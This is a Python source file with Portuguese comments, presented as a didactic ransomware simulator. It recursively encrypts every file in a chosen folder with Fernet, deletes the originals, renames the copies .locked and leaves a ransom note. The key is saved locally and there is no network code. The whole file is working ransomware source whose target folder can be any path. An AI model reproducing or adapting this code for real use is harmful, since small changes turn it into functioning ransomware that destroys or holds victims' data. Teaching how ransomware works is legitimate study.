"""
ransomware_sim.py - Ransomware didático
Criptografa SOMENTE a pasta informada (padrão: ./arquivos_teste).
Gera chave.key, renomeia os arquivos para .locked e deixa uma nota de resgate.
"""

import argparse
import sys
from pathlib import Path

from cryptography.fernet import Fernet

EXT = ".locked"
NOME_CHAVE = "chave.key"
NOME_NOTA = "LEIA-ME.txt"

NOTA = """=================================================
        SEUS ARQUIVOS FORAM CRIPTOGRAFADOS
=================================================

Todos os arquivos desta pasta viraram *.locked e
usam AES-128 (Fernet).

Para recuperar, rode:

    python descriptografa.py

A chave está em: chave.key
Guarde-a. Sem ela os dados não voltam.

Boa sorte.
=================================================
"""


def coletar_alvos(pasta: Path, chave: Path, nota: Path) -> list[Path]:
    """Lista arquivos elegíveis, ignorando chave, nota e já criptografados."""
    ignorar = {chave.resolve(), nota.resolve()}
    return [
        p
        for p in pasta.rglob("*")
        if p.is_file() and p.suffix != EXT and p.resolve() not in ignorar
    ]


def criptografar(arquivo: Path, fernet: Fernet) -> None:
    dados = arquivo.read_bytes()
    destino = arquivo.with_suffix(arquivo.suffix + EXT)
    destino.write_bytes(fernet.encrypt(dados))
    arquivo.unlink()


def main() -> None:
    ap = argparse.ArgumentParser(description="Simulador de ransomware (didático)")
    ap.add_argument("--pasta", default="arquivos_teste", help="pasta alvo")
    ap.add_argument("--chave", default=NOME_CHAVE, help="arquivo da chave")
    args = ap.parse_args()

    pasta = Path(args.pasta).resolve()
    chave_path = Path(args.chave).resolve()
    nota_path = pasta / NOME_NOTA

    if not pasta.is_dir():
        sys.exit(f"[!] Pasta não encontrada: {pasta}")
    if chave_path.exists():
        sys.exit(f"[!] {chave_path.name} já existe. Apague (ou use --chave) para gerar nova.")

    # 1) gera e persiste a chave
    chave = Fernet.generate_key()
    chave_path.write_bytes(chave)
    fernet = Fernet(chave)
    print(f"[+] Chave gerada: {chave_path}")

    # 2) criptografa
    alvos = coletar_alvos(pasta, chave_path, nota_path)
    if not alvos:
        print("[i] Nenhum arquivo para criptografar.")
        return

    ok = 0
    for arquivo in alvos:
        try:
            criptografar(arquivo, fernet)
            ok += 1
            print(f"    [x] {arquivo.relative_to(pasta)}")
        except Exception as e:
            print(f"    [-] falhou {arquivo}: {e}")

    # 3) nota de resgate
    nota_path.write_text(NOTA, encoding="utf-8")

    print(f"\n[+] {ok}/{len(alvos)} arquivos criptografados.")
    print(f"[+] Nota deixada em: {nota_path}")


if __name__ == "__main__":
    main()